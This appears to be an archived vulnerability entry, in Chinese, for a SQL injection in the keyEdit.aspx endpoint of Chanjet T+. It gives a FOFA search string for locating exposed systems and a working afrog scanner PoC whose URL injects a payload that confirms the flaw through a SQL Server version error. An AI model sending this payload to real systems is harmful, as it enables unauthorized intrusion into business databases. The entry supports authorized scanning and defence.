---
title: 'changjietong-tplus-keyedit-sqli: 畅捷通TPlus-keyEdit.aspx-SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: ChangPoint TPlus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/changjietong-tplus-keyedit-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Z5351MtDHEnyxzzvlcxZGT_2ALkr8MAms7i8MuvzkDI8BxMb46qqecpvzVn6xfshQKDu6tDfWcfQlIchUv_bFCFm3VI31tL4tiTfpdQoltOGxacOU13NuYJZ_fjs9Bg
references:
- https://www.cnblogs.com/LeouMaster/p/18190505
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E7%95%85%E6%8D%B7%E9%80%9ATPlus-keyEdit.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2024-5653
- https://blog.csdn.net/qq_36618918/article/details/138730395
- https://cn-sec.com/archives/2842430.html
- https://netc.shcmusic.edu.cn/2024/0522/c1811a54193/pagem.htm
- https://cn-sec.com/archives/2718186.html
- https://www.ddpoc.com/DVB-2024-7022.html
---

# changjietong-tplus-keyedit-sqli: 畅捷通TPlus-keyEdit.aspx-SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z5351MtDHEnyxzzvlcxZGT_2ALkr8MAms7i8MuvzkDI8BxMb46qqecpvzVn6xfshQKDu6tDfWcfQlIchUv_bFCFm3VI31tL4tiTfpdQoltOGxacOU13NuYJZ_fjs9Bg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ChangPoint TPlus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

该系统的keyEdit.aspx接口存在sql注入漏洞fofa: app="畅捷通-TPlus"

## PoC

```yaml
id: changjietong-tplus-keyedit-sqli

info:
  name: 畅捷通TPlus-keyEdit.aspx-SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    该系统的keyEdit.aspx接口存在sql注入漏洞
    fofa: app="畅捷通-TPlus"
  reference:
    - https://blog.csdn.net/weixin_43981050/article/details/138958397
  tags: changjietong,sqli
  created: 2025/08/29

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: GET
      path: /tplus/UFAQD/keyEdit.aspx?KeyID=222%27%20and%201=(select%20@@version)%20--&preload=1
    expression: >-
      response.status == 500 && response.body.bcontains(b"Microsoft SQL Server")

expression: r0()
```

独立文件：[`pocs/2025/2025_changjietong-tplus-keyedit-sqli-畅捷通tplus-keyedit-aspx-sql注入漏洞.yaml`](../../pocs/2025/2025_changjietong-tplus-keyedit-sqli-畅捷通tplus-keyedit-aspx-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/changjietong-tplus-keyedit-sqli.yaml
- https://www.cnblogs.com/LeouMaster/p/18190505
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E7%95%85%E6%8D%B7%E9%80%9ATPlus-keyEdit.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2024-5653
- https://blog.csdn.net/qq_36618918/article/details/138730395
- https://cn-sec.com/archives/2842430.html
- https://netc.shcmusic.edu.cn/2024/0522/c1811a54193/pagem.htm
- https://cn-sec.com/archives/2718186.html
- https://www.ddpoc.com/DVB-2024-7022.html
